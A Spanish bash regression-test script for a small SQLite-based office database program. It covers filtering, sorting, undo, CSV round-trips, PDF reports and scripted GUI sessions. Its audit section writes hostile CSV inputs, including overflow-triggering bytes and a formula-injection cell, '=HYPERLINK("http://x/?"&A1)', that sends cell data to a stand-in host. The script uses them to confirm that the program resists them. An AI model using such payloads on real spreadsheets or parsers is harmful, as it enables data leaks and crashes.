#!/bin/bash
# Copyright (C) 2026 Carlos Sanz y contribuidores. GPL-2.0 o posterior.
# oficina/oficina2/pruebas_datos.sh [CARPETA]
# Datos 2 (la base de datos de la oficina 2 de Hispa-Pentium, la de la
# Oficina 64 con la cara clásica) en el anfitrión, con ASan y UBSan
# (hacer.sh DATOS ... asan): el motor sin ventana (la base de ejemplo, las consultas con filtros
# y orden en español, deshacer y rehacer, los tipos, el CSV de ida y vuelta
# con ñ, tildes, «€» y Latin-1, el informe en PDF con grupos y totales, que
# la base la abra el sqlite3 de Linux) y la ventana (la ventana de mentira de
# oficina/comun/so_anfitrion.c, con guiones: la bienvenida, el ejemplo, la
# fila «Nuevo», un valor que no vale, deshacer, filtrar, guardar la
# consulta, el informe, el formulario, la estructura, una tabla nueva), con
# capturas a 1024 × 700 y a 800 × 600, lo que da un Pentium (en CARPETA/cap
# y, en PNG, en CARPETA/png). Dice «bien»/«MAL» de cada cosa y acaba con
# «N bien, M mal». Sin «make -j».
# Viene de nucleo64/programas/oficina64/pruebas_datos.sh (Hispa-64). Lo que
# cambia: se compila con hacer.sh (allí hazoficina64.sh); la cara clásica no
# tiene tema oscuro ni letra a escala, así que las capturas «oscuro» y las de
# 1280 × 800 y 1920 × 1080 pasan a ser las de 1024 × 700 y 800 × 600 con el
# tema clásico (y la bienvenida a 800 × 600, con los botones uno debajo de
# otro). Lo propio de Hispa-Pentium (SQLite sin archivos, el guardado en tres
# pasos, el tope de 64 MB) no pasa por aquí (OFI_PENTIUM): se prueba en QEMU.
set -u
AQUI=$(cd "$(dirname "$0")" && pwd)
R=$(cd "$AQUI/../../../.." && pwd)
T=${1:-$(mktemp -d)}
mkdir -p "$T"; T=$(cd "$T" && pwd)
rm -rf "$T/cfg" "$T/cfg-vacia" "$T/w" "$T/cap" "$T/png" "$T/casa"
mkdir -p "$T/cap" "$T/png" "$T/w/C:/DOCUMENT"
B=$T/bin
nok=0; fail=0
ok() { echo "  bien: $*"; nok=$((nok + 1)); }
ko() { echo "  MAL:  $*"; fail=$((fail + 1)); }
asan() { grep -q "Sanitizer\|runtime error" "$1" && echo " [ASan/UBSan: $(grep -m1 'Sanitizer\|runtime error' "$1")]"; }
echo "== Datos en el anfitrión (ASan y UBSan) =="
# (DATOS_HECHO=1: el DATOS que ya hay en CARPETA/bin, sin volver a hacerlo)
if [ "${DATOS_HECHO:-0}" = 1 ] && [ -x "$B/DATOS" ]; then echo "(DATOS ya hecho)" > "$T/haz.txt"
elif ! { mkdir -p "$B" && nice bash "$AQUI/hacer.sh" DATOS "$B/DATOS" asan > "$T/haz.txt" 2>&1; } || [ ! -x "$B/DATOS" ]; then
  ko "no se compila: $(grep -m3 error "$T/haz.txt" | paste -sd '|')"; echo "== Datos: $nok bien, $fail mal"; exit 1
fi
if grep -q "datos[a-z_]*\.c.*warning" "$T/haz.txt"; then ko "avisos al compilar: $(grep -m3 'datos.*warning' "$T/haz.txt" | paste -sd '|')"; else ok "se compila sin avisos (-Wall -Wextra): $(tail -1 "$T/haz.txt")"; fi
mkdir -p "$T/casa"
export HOME=$T/casa OFI_CARPETA=$T/cfg OFI_CAPTURAS=$T/cap OFI_DEJAVU=$R/terceros/dejavu/DejaVuSans.ttf OFI_FECHA_FIJA=1 TZ=CET-1CEST,M3.5.0,M10.5.0/3 ASAN_OPTIONS=detect_leaks=0
cd "$T/w" || exit 1
D=$B/DATOS
lim() { timeout 120 "$@"; }

# ---- 1. el motor, sin ventana ----
lim "$D" --ejemplo socios.sqlite > e.txt 2>&1
t=$(lim "$D" --tablas socios.sqlite 2>&1)
if grep -q "^Socios (12): Nombre=Texto Apellidos=Texto Población=Texto Alta=Fecha Cuota=Moneda Al día=Sí/No$" <<< "$t" \
   && grep -q "^consulta Socios de Alicante (Socios): Población es igual a «Alicante» · por Apellidos ↑" <<< "$t" && [ -z "$(asan e.txt)" ]; then
  ok "la base de ejemplo: «Socios» con 12 registros y los cinco tipos, y la consulta guardada «Socios de Alicante»"
else ko "la base de ejemplo: $(paste -sd '|' <<< "$t")$(asan e.txt)"; fi
c1=$(lim "$D" --consulta socios.sqlite Socios "Población~ALICANTE" --orden Apellidos 2>&1 | cut -f2 | paste -sd '|')
if [ "$c1" = "Apellidos|López Muñoz|Muñoz Herrero|Navarro Díaz|Núñez Ibáñez|Pérez Gómez|(5)" ]; then
  ok "filtrar sin mirar mayúsculas («ALICANTE») y ordenar en español (la ñ después de la n: Navarro, Núñez): $c1"
else ko "filtrar y ordenar: $c1"; fi
c2=$(lim "$D" --consulta socios.sqlite Socios "Alta=entre 1/1/2022 y 31/12/2022" "Al día=sí" --orden "Alta-" 2>&1 | cut -f1,4 | paste -sd '|')
c3=$(lim "$D" --consulta socios.sqlite Socios "Cuota>40" 2>&1 | tail -1)
c4=$(lim "$D" --consulta socios.sqlite Socios "Apellidos^nuñ" 2>&1 | sed -n 2p | cut -f1)
c5=$(lim "$D" --consulta socios.sqlite Socios "Nombre~angeles" 2>&1 | sed -n 2p | cut -f1)
if [ "$c2" = "Nombre	Alta|Carmen	30/11/2022|Begoña	17/03/2022|Juan	02/02/2022|(3)" ] && [ "$c3" = "(5)" ] && [ "$c4" = "María" ] && [ "$c5" = "Ángeles" ]; then
  ok "las condiciones: fechas «entre» y sí/no con el orden de mayor a menor; «Cuota > 40» (5); «empieza por nuñ» (María); «angeles» sin tilde (Ángeles)"
else ko "las condiciones: «$c2» «$c3» «$c4» «$c5»"; fi
p1=$(lim "$D" --pon socios.sqlite Socios 1 Alta "31/02/2026" 2>&1); p2=$(lim "$D" --pon socios.sqlite Socios 1 Cuota "abc" 2>&1)
lim "$D" --pon socios.sqlite Socios 1 Cuota "1.234,5" > /dev/null 2>&1; p3=$(lim "$D" --consulta socios.sqlite Socios "Nombre=María" 2>&1 | sed -n 2p | cut -f5)
lim "$D" --pon socios.sqlite Socios 1 Cuota "30" > /dev/null 2>&1
if [ "$p1" = "no vale: no es una fecha (por ejemplo, 4/12/2026)" ] && [ "$p2" = "no vale: no es una cantidad (por ejemplo, 12,50)" ] && [ "$p3" = "1.234,50 €" ]; then
  ok "los tipos: el 31 de febrero no es una fecha, «abc» no es una cantidad, «1.234,5» se guarda y se ve «$p3»"
else ko "los tipos: «$p1» «$p2» «$p3»"; fi
cp socios.sqlite deshacer.sqlite
dh=$(lim "$D" --prueba-deshacer deshacer.sqlite 2>&1)
if grep -q "^deshecho: el registro nuevo$" <<< "$dh" && grep -q "^deshecho todo (3 pasos): 12 registros (antes 12), el primero «María», el segundo «José»$" <<< "$dh" \
   && grep -q "^rehecho todo: 12 registros, el primero «Mariví», el último «Nuevo» con 12,50 €$" <<< "$dh"; then
  ok "deshacer y rehacer sin límite: un cambio, un registro borrado y uno nuevo con dos campos (un solo paso); todo atrás y todo otra vez"
else ko "deshacer: $(paste -sd '|' <<< "$dh")"; fi
# el CSV: de ida y vuelta, y uno de fuera en Latin-1 (Windows-1252) con «;» dentro de las comillas
lim "$D" --exporta socios.sqlite Socios ida.csv > /dev/null 2>&1
lim "$D" --exporta socios.sqlite "Socios de Alicante" coma.csv , > /dev/null 2>&1
im=$(lim "$D" --csv-a-base ida.csv vuelta.sqlite Copia 2>&1)
v1=$(lim "$D" --consulta vuelta.sqlite Copia --orden Apellidos 2>&1 | md5sum); v2=$(lim "$D" --consulta socios.sqlite Socios --orden Apellidos 2>&1 | sed '1!b' | md5sum)
printf 'Código;Ciudad;Teléfono;Importe;Pagado\n03001;Alicante;965 123 456;1.234,50 €;sí\n46001;"Valencia; capital";963 000 000;12,5 €;no\n' | iconv -f utf-8 -t cp1252 > latin1.csv
l1=$(lim "$D" --csv-a-base latin1.csv vuelta.sqlite Fuera 2>&1); l2=$(lim "$D" --consulta vuelta.sqlite Fuera 2>&1 | sed -n 3p)
if head -c 3 ida.csv | od -An -tx1 | grep -q "ef bb bf" && grep -q "^María;Núñez Ibáñez;Alicante;12/01/2019;30,00 €;Sí" ida.csv \
   && grep -q "^Ángeles,López Muñoz,Alicante,2021-09-21,45.00,No" coma.csv && [ "$v1" = "$v2" ] \
   && [ "$im" = "importadas 12 filas en «Copia»: Nombre (Texto), Apellidos (Texto), Población (Texto), Alta (Fecha), Cuota (Moneda), Al día (Sí/No)" ] \
   && grep -q "Código (Texto), Ciudad (Texto), Teléfono (Texto), Importe (Moneda), Pagado (Sí/No)" <<< "$l1" && [ "$l2" = "46001	Valencia; capital	963 000 000	12,50 €	No" ]; then
  ok "el CSV: con «;» (BOM, coma decimal, «€») y con «,» (punto, fechas ISO); de ida y vuelta, igual; uno de Windows en Latin-1 con «;» entre comillas: el 03001 y el teléfono, texto; los «€», moneda"
else ko "el CSV: «$im» «$l1» «$l2» $( [ "$v1" = "$v2" ] || echo "(la vuelta no es igual)")"; fi
# (auditoría 06/12/2026) lo hostil: un CSV con 300 «0x80» (el «€» de Windows,
# 3 octetos en UTF-8: con 2 por octeto se desbordaba el montón), 1e300 (66
# octetos en un búfer de 64 en la pila al ponerle los puntos), dos columnas
# con el mismo nombre de 70 letras (el bucle de «Nombre 2» no acababa) y una
# celda con una fórmula, que al exportar lleva un apóstrofo delante (y un
# número negativo, no)
{ printf 'Nombre\n'; head -c 300 /dev/zero | tr '\0' '\200'; printf 'ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ\n'; } > hostil1.csv
printf 'Importe\n1e300\n' > hostil2.csv
a70=$(printf 'A%.0s' $(seq 70)); printf '%s;%s\n1;2\n' "$a70" "$a70" > hostil3.csv
printf 'Nombre;Saldo\n=HYPERLINK("http://x/?"&A1);-5\n' > hostil4.csv
h1=$(lim "$D" --csv-a-base hostil1.csv hostil.sqlite H1 2>&1)
h2=$(lim "$D" --csv-a-base hostil2.csv hostil.sqlite H2 2>&1; lim "$D" --consulta hostil.sqlite H2 2>&1)
h3=$(timeout 20 "$D" --csv-a-base hostil3.csv hostil.sqlite H3 2>&1; echo "rc=$?")
lim "$D" --csv-a-base hostil4.csv hostil.sqlite H4 > /dev/null 2>&1; lim "$D" --exporta hostil.sqlite H4 hostil4-sal.csv > /dev/null 2>&1
if grep -q '^importadas 1 filas' <<< "$h1" && ! grep -q -E 'AddressSanitizer|runtime error' <<< "$h1$h2$h3" && grep -q '^importadas 1 filas' <<< "$h2" \
   && grep -q 'rc=0' <<< "$h3" && grep -q "^'=HYPERLINK" hostil4-sal.csv && grep -q -- ';-5' hostil4-sal.csv; then
  ok "(auditoría) lo hostil: 300 «0x80», 1e300, dos columnas de 70 letras iguales y una fórmula (al exportar, con apóstrofo; el -5, como número)"
else ko "(auditoría) lo hostil: «$(head -c 200 <<< "$h1")» «$(head -c 200 <<< "$h2")» «$(tail -c 100 <<< "$h3")» $(head -3 hostil4-sal.csv 2>/dev/null | paste -sd '|')"; fi
# (auditoría 06/12/2026) unas comillas sin cerrar: antes se importaba la fila
# 1 y se perdía en silencio lo demás (desde las comillas hasta el final)
printf 'Nombre;Nota\nAna;"buena\nLuis;mala\nEva;regular\n' > comillas.csv
cs=$(lim "$D" --csv-a-base comillas.csv hostil.sqlite C1 2>&1; echo "rc=$?")
if grep -q 'comillas sin cerrar (en la fila 2): no se ha importado nada' <<< "$cs" && ! grep -q '^importadas' <<< "$cs" \
   && ! grep -q -E 'AddressSanitizer|runtime error' <<< "$cs"; then
  ok "(auditoría) unas comillas sin cerrar: no se importa nada y se dice en qué fila"
else ko "(auditoría) comillas sin cerrar: «$(head -c 300 <<< "$cs")»"; fi
inf=$(lim "$D" --informe socios.sqlite Socios informe.pdf --agrupa Población --totales --titulo "Socios por población" 2>&1)
lim "$D" --informe socios.sqlite Socios largo.pdf --apaisado "Nombre!=" > /dev/null 2>&1
if command -v pdftotext > /dev/null; then
  pt=$(pdftotext -layout informe.pdf - 2>/dev/null)
  if [ "$inf" = "informe informe.pdf: 1 página" ] && grep -q "Socios por población" <<< "$pt" && grep -q "Población: Bilbao (1)" <<< "$pt" \
     && grep -q "Subtotal de Alicante.*210,00 €" <<< "$pt" && grep -q "Total (12 registros).*450,00 €" <<< "$pt" && grep -q "Núñez Ibáñez" <<< "$pt" && grep -q "Página 1 de 1" <<< "$pt"; then
    ok "el informe en PDF (pdftotext lo lee): los grupos por población, los subtotales (Alicante 210,00 €), el total (450,00 €), las tildes y «Página 1 de 1»"
  else ko "el informe: «$inf» $(grep -E 'Subtotal|Total' <<< "$pt" | paste -sd '|')"; fi
else
  if [ "$inf" = "informe informe.pdf: 1 página" ] && head -c 5 informe.pdf | grep -q "%PDF"; then ok "el informe en PDF (sin pdftotext: solo que es un PDF)"; else ko "el informe: $inf"; fi
fi
if command -v sqlite3 > /dev/null; then
  s1=$(sqlite3 socios.sqlite "PRAGMA integrity_check; SELECT count(*) FROM Socios; SELECT Alta, Cuota, \"Al día\" FROM Socios WHERE Nombre='Iñaki';" 2>&1 | paste -sd '|')
  if [ "$s1" = "ok|12|2022-07-08|30.0|0" ]; then ok "el sqlite3 de Linux abre la base: íntegra, 12 socios, la fecha en ISO, la cantidad como número y el sí/no como 0"
  else ko "sqlite3: $s1"; fi
else ok "(sin sqlite3 en el anfitrión: no se mira con él)"; fi
z=$(lim "$D" --consulta socios.sqlite NoEsta 2>&1); echo "no soy una base" > falsa.sqlite; z2=$(lim "$D" --tablas falsa.sqlite 2>&1)
if grep -q "No está la tabla «NoEsta»" <<< "$z" && grep -q "no es una base de datos" <<< "$z2"; then
  ok "lo que no está: «$(tail -1 <<< "$z" | cut -c8-)»; un archivo que no es una base: «$(tail -1 <<< "$z2" | cut -c8-)»"
else ko "los errores: «$z» «$z2»"; fi

# ---- 2. la ventana ----
png() { for f in "$@"; do [ -f "$T/cap/$f.ppm" ] && { pnmtopng "$T/cap/$f.ppm" > "$T/png/$f.png" 2> /dev/null || convert "$T/cap/$f.ppm" "$T/png/$f.png" 2> /dev/null; }; done; }
# (sin base: la bienvenida; el ejemplo desde el menú Archivo (F10): la 3.ª opción)
cat > g1.txt << 'EOF'
captura d-bienvenida
tecla f10
elige 2
captura d-hoja
tecla ctrl-fin
escribe Zoe
tecla ret
marca nuevo-hecho
tecla ctrl-inicio
tecla der
tecla der
tecla der
tecla der
escribe abc
tecla ret
captura d-mal
tecla esc
tecla ctrl-z
marca deshecho
tecla ctrl-inicio
tecla der
tecla der
tecla ctrl-f
captura d-filtro
escribe alic
tecla ret
tecla ctrl-g
escribe Alicantinos
tecla ret
captura d-filtrada
tecla ctrl-p
captura d-informe
tecla ret
tecla ret
tecla ctrl-2
tecla avpag
captura d-form
tecla ctrl-3
captura d-estructura
tecla ctrl-1
tecla ctrl-t
tecla ret
captura d-tabla-nueva
escribe Primera
tecla ret
EOF
OFI_GUION=$T/w/g1.txt OFI_VENTANA=1024x700 lim "$D" > v1.txt 2>&1
EJ="$T/w/C:/DOCUMENT/Ejemplo de Datos.sqlite"
if grep -q "^datos: base C:\\\\DOCUMENT\\\\Ejemplo de Datos.sqlite (1 tablas, 1 consultas)" v1.txt && [ -s "$EJ" ] && [ -s "$T/cap/d-bienvenida.ppm" ]; then
  ok "la ventana sin base: la bienvenida; «Una base de ejemplo» (menú Archivo, con F10) la hace en Documentos y la abre"
else ko "la bienvenida y el ejemplo: $(grep -E '^datos: (base|aviso)' v1.txt | head -3 | paste -sd '|')$(asan v1.txt)"; fi
if grep -q "^datos: registro nuevo (Nombre = «Zoe»): 13 registros" v1.txt && grep -q "^datos: no vale «abc» en Cuota: no es una cantidad" v1.txt \
   && grep -q "^datos: deshecho el registro nuevo: 12 registros" v1.txt; then
  ok "la hoja: lo escrito en la fila «Nuevo» hace un registro (13); «abc» en Cuota no vale (y lo dice); Ctrl+Z quita el registro nuevo (12)"
else ko "la hoja: $(grep -E '^datos: (registro|no vale|deshecho)' v1.txt | paste -sd '|')$(asan v1.txt)"; fi
if grep -q "^datos: filtro: Población contiene «alic»: 5 registros" v1.txt && grep -q "^datos: consulta guardada «Alicantinos»" v1.txt \
   && grep -q "^datos: informe C:\\\\DOCUMENT\\\\Alicantinos.pdf (1 páginas)" v1.txt && [ -s "$T/w/C:/DOCUMENT/Alicantinos.pdf" ]; then
  ok "filtrar (Ctrl+F: Población contiene «alic», 5), guardar la consulta (Ctrl+G: «Alicantinos») y su informe en PDF (Ctrl+P), al lado de la base"
else ko "filtrar, consulta, informe: $(grep -E '^datos: (filtro|consulta|informe)' v1.txt | paste -sd '|')$(asan v1.txt)"; fi
if grep -q "^datos: vista formulario" v1.txt && grep -q "^datos: registro 2 de 5" v1.txt && grep -q "^datos: vista estructura" v1.txt \
   && grep -q "^datos: tabla nueva «Tabla nueva» (3 campos)" v1.txt && grep -q "^datos: registro nuevo (Nombre = «Primera»): 1 registros" v1.txt; then
  ok "el formulario (AvPág: el registro 2 de 5), la estructura y una tabla nueva (Ctrl+T, con 3 campos) con su primer registro"
else ko "formulario, estructura, tabla nueva: $(grep -E '^datos: (vista|registro|tabla nueva)' v1.txt | paste -sd '|')$(asan v1.txt)"; fi
if [ -z "$(asan v1.txt)" ] && command -v sqlite3 > /dev/null; then
  s2=$(sqlite3 "$EJ" "SELECT count(*) FROM Socios; SELECT count(*) FROM \"Tabla nueva\"; SELECT nombre FROM _hispa_consultas ORDER BY nombre;" 2>&1 | paste -sd '|')
  if [ "$s2" = "12|1|Alicantinos|Socios de Alicante" ]; then ok "todo quedó en la base sin «Guardar» (sqlite3: 12 socios, la tabla nueva con su registro, las dos consultas)"
  else ko "lo guardado: $s2"; fi
elif [ -n "$(asan v1.txt)" ]; then ko "la ventana:$(asan v1.txt)"; fi
# a 800 × 600 (la pantalla de un Pentium); y la última base se abre sola
cat > g2.txt << 'EOF'
captura d-800-hoja
tecla ctrl-2
captura d-800-form
tecla ctrl-1
tecla ctrl-f
captura d-800-filtro
tecla esc
tecla ctrl-3
captura d-800-estructura
EOF
OFI_GUION=$T/w/g2.txt OFI_VENTANA=800x600 lim "$D" > v2.txt 2>&1
if grep -q "^datos: base C:\\\\DOCUMENT\\\\Ejemplo de Datos.sqlite" v2.txt && grep -q "^ventana: «Datos» 800x600" v2.txt && grep -q "tema clásico" v2.txt && [ -s "$T/cap/d-800-form.ppm" ] && [ -z "$(asan v2.txt)" ]; then
  ok "en 800 × 600 (tema clásico): se abre sola la base de la última vez; la hoja, el formulario, el filtro y la estructura"
else ko "800 × 600: $(grep -E '^datos: (base|ventana)' v2.txt | paste -sd '|')$(asan v2.txt)"; fi
# la bienvenida a 800 × 600: sin base (otra carpeta de ajustes: no hay «última»)
printf 'captura d-800-bienvenida\n' > g3.txt
OFI_CARPETA=$T/cfg-vacia OFI_GUION=$T/w/g3.txt OFI_VENTANA=800x600 lim "$D" > v3.txt 2>&1
if [ -s "$T/cap/d-800-bienvenida.ppm" ] && ! grep -q "^datos: base" v3.txt && [ -z "$(asan v3.txt)" ]; then
  ok "la bienvenida a 800 × 600 (sin base abierta)"
else ko "la bienvenida a 800 × 600: $(grep -E '^datos: ' v3.txt | head -3 | paste -sd '|')$(asan v3.txt)"; fi
# ---- 3. los menús y la barra de herramientas (pruebas_menus.sh) ----
. "$AQUI/pruebas_menus.sh"
menus_lee v1.txt
P=$D
menus_prueba datos ""
# los grises y las marcas; el formulario con el teclado (Alt+V y su opción) y la barra
{ echo "tecla alt-e"; echo "elige -1"; echo "tecla alt-v"; echo "elige 1"; echo "tecla alt-v"; echo "elige -1"; echo "clic $(barra 24)"; } > gm1.txt
OFI_GUION=$T/w/gm1.txt OFI_VENTANA=1024x700 lim "$D" > vm1.txt 2>&1
g=$(grises vm1.txt 1); o2=$(opciones vm1.txt 2); o3=$(opciones vm1.txt 3)
if [ -n "$g" ] && [ $((g & 0x3)) = 3 ] && grep -q '^» Hoja de datos (Ctrl+1)|Formulario (Ctrl+2)|' <<< "$o2" && grep -q '^Hoja de datos (Ctrl+1)|» Formulario (Ctrl+2)|' <<< "$o3" \
   && [ "$(grep -c '^datos: vista formulario' vm1.txt)" = 1 ] && grep -q '^datos: vista hoja' vm1.txt && [ -z "$(asan vm1.txt)" ]; then
  ok "los menús con el teclado: Alt+E (Deshacer y Rehacer en gris: $g), Alt+V «» Hoja de datos», elegir «Formulario» y verlo marcado; «Hoja de datos» de la barra"
else ko "los menús de Datos: grises «$g», Ver «$o2» y «$o3»; $(grep '^datos: vista' vm1.txt | paste -sd '|')$(asan vm1.txt)"; fi
# la ayuda del menú «?», también sin base abierta
printf 'clic %s %s\nelige 0\n' "$(mx '&?')" "$MY" > gm2.txt
OFI_CARPETA=$T/cfg-vacia OFI_GUION=$T/w/gm2.txt OFI_VENTANA=800x600 lim "$D" > vm2.txt 2>&1
if grep -q 'cuadro «Las teclas de Datos»' vm2.txt && ! grep -q "^datos: base" vm2.txt && [ -z "$(asan vm2.txt)" ]; then ok "«?» > «Ayuda» sin base abierta: el cuadro de las teclas"
else ko "la ayuda sin base: $(grep -E 'cuadro|elegido' vm2.txt | paste -sd '|')$(asan vm2.txt)"; fi
# (revisión 10/12/2026) una base ajena con _hispa_consultas a NULL (nombre o tabla)
rm -f nulos.sqlite
sqlite3 nulos.sqlite "CREATE TABLE T (a TEXT); INSERT INTO T VALUES ('x'); CREATE TABLE _hispa_consultas (nombre TEXT, tabla TEXT, definicion TEXT);
  INSERT INTO _hispa_consultas VALUES (NULL, NULL, NULL); INSERT INTO _hispa_consultas VALUES ('q', NULL, NULL);" 2> /dev/null
n1=$(lim "$D" --tablas nulos.sqlite 2>&1); n2=$(lim "$D" --consulta nulos.sqlite q 2>&1)
if grep -q "^T (1): a=Texto" <<< "$n1" && grep -q "consulta q" <<< "$n1" && ! grep -q -E 'Sanitizer|runtime error' <<< "$n1$n2"; then
  ok "(revisión) una base con consultas guardadas a NULL se abre (sin leer de NULL)"
else ko "(revisión) las consultas a NULL: $(head -c 300 <<< "$n1$n2" | paste -sd '|')"; fi
# (revisión 10/12/2026) 1234 se ve «1.234»: F2 + Intro no lo cambia (antes
# quedaba 1,234) y el total del informe es 2.234 (antes 2,234)
rm -f num.sqlite; printf 'Cantidad;Precio\n1234;1234,5\n1000;2\n' > num.csv
lim "$D" --csv-a-base num.csv num.sqlite T > /dev/null 2>&1
printf 'tecla f2\ntecla ret\npasa 1\n' > gnum.txt
OFI_GUION=$T/w/gnum.txt OFI_VENTANA=1024x700 lim "$D" num.sqlite > vnum.txt 2>&1
c=$(lim "$D" --consulta num.sqlite T 2>&1 | sed -n 2p | cut -f1)
lim "$D" --informe num.sqlite T num.pdf --totales > /dev/null 2>&1
tot=$(pdftotext -layout num.pdf - 2> /dev/null | grep -E '^ +[0-9.,]+ +[0-9.,]+ *$' | tail -1 | tr -s ' ')
if [ "$c" = "1.234" ] && [ "$tot" = " 2.234 1.236,5" ] && grep -q "celda 1,1 (Cantidad) = «1.234»" vnum.txt && [ -z "$(asan vnum.txt)" ]; then
  ok "(revisión) F2 + Intro en «1.234» lo deja en 1234 y el total del informe suma los valores (2.234)"
else ko "(revisión) los números al cambiarlos: «$c», total «$tot»$(asan vnum.txt)"; fi
# (vuelta del 10/12/2026) los INTEGER de una base de otro programa: se ven
# enteros y exactos (antes, por el double: «1.234.567.890.123.456.768») y
# F2 + Intro los deja como estaban (enteros, con el mismo valor); y (637daf91)
# un REAL como 0,1 o 1234,5678901234567 tampoco cambia con F2 + Intro
rm -f ent.sqlite
sqlite3 ent.sqlite "CREATE TABLE T (n INTEGER, r REAL, m MONEY); INSERT INTO T VALUES (1234567890123456789, 0.1, 1234567890123456789);
  INSERT INTO T VALUES (9007199254740993, 1234.5678901234567, 9007199254740993); INSERT INTO T VALUES (123456789012345678, 9007199254740992.0, 12);" 2> /dev/null
e0=$(lim "$D" --consulta ent.sqlite T 2>&1)
printf 'tecla f2\ntecla ret\npasa 1\ntecla f2\ntecla ret\npasa 1\ntecla f2\ntecla ret\npasa 1\n' > gent.txt
printf 'tecla tab\ntecla f2\ntecla ret\npasa 1\ntecla f2\ntecla ret\npasa 1\ntecla f2\ntecla ret\npasa 1\n' > gent2.txt
OFI_GUION=$T/w/gent.txt OFI_VENTANA=1024x700 lim "$D" ent.sqlite > vent.txt 2>&1
OFI_GUION=$T/w/gent2.txt OFI_VENTANA=1024x700 lim "$D" ent.sqlite >> vent.txt 2>&1
# (vuelta, 2.ª) y la columna MONEY (una cantidad): también enteros exactos
printf 'tecla tab\ntecla tab\ntecla f2\ntecla ret\npasa 1\ntecla f2\ntecla ret\npasa 1\ntecla f2\ntecla ret\npasa 1\n' > gent3.txt
OFI_GUION=$T/w/gent3.txt OFI_VENTANA=1024x700 lim "$D" ent.sqlite >> vent.txt 2>&1
e1=$(sqlite3 ent.sqlite "SELECT n, typeof(n), typeof(r), r IN (0.1, 1234.5678901234567, 9007199254740992.0), m, typeof(m) FROM T ORDER BY rowid" 2> /dev/null | paste -sd ' ')
ne=$(grep -c "^datos: celda [1-3],[123] " vent.txt)
if grep -q "^1.234.567.890.123.456.789"$'\t' <<< "$e0" && grep -q "^9.007.199.254.740.993"$'\t' <<< "$e0" && grep -q "^123.456.789.012.345.678"$'\t' <<< "$e0" \
   && [ "$e1" = "1234567890123456789|integer|real|1|1234567890123456789|integer 9007199254740993|integer|real|1|9007199254740993|integer 123456789012345678|integer|real|1|12|integer" ] \
   && grep -q $'\t9.007.199.254.740.993,00 €$' <<< "$e0" \
   && [ "$ne" -ge 9 ] && [ -z "$(asan vent.txt)" ]; then
  ok "(vuelta) los INTEGER de una base ajena se ven enteros (1.234.567.890.123.456.789, 9.007.199.254.740.993) y F2 + Intro en las 9 celdas los deja iguales: enteros (también en la columna MONEY: 9.007.199.254.740.993,00 €), y los REAL (0,1, 1234,5678901234567) con su valor"
else ko "(vuelta) los enteros: «$(head -4 <<< "$e0" | paste -sd '|')»; tras F2 + Intro: «$e1»; $ne celdas cambiadas$(asan vent.txt)"; fi
# (revisión 10/12/2026) dos tablas que solo se distinguen pasada la letra 63:
# la larga no se enseña (antes salían dos con el mismo nombre, y borrar la
# segunda borraba la primera); una con un campo de 70 letras no se abre
rm -f largo.sqlite; L63=$(printf 'N%.0s' $(seq 63))
sqlite3 largo.sqlite "CREATE TABLE \"$L63\" (a TEXT); CREATE TABLE \"${L63}XYZ\" (b TEXT); CREATE TABLE C (\"${L63}XYZ\" TEXT);" 2> /dev/null
l1=$(lim "$D" --tablas largo.sqlite 2>&1)
if [ "$(grep -c "^$L63 " <<< "$l1")" = 1 ] && grep -q "más de 63 letras: no se enseña" <<< "$l1" && grep -q "^C (0): *$" <<< "$l1" && ! grep -q -E 'Sanitizer|runtime error' <<< "$l1"; then
  ok "(revisión) los nombres de más de 63 letras: la tabla no se enseña (no se confunde con otra) y la del campo largo no se abre"
else ko "(revisión) los nombres largos: $(cut -c1-80 <<< "$l1" | paste -sd '|')"; fi
png $(cd "$T/cap" && ls d-*.ppm | sed 's/\.ppm$//')
echo "  (las capturas: $T/png)"
echo "== Datos: $nok bien, $fail mal"
[ "$fail" = 0 ]
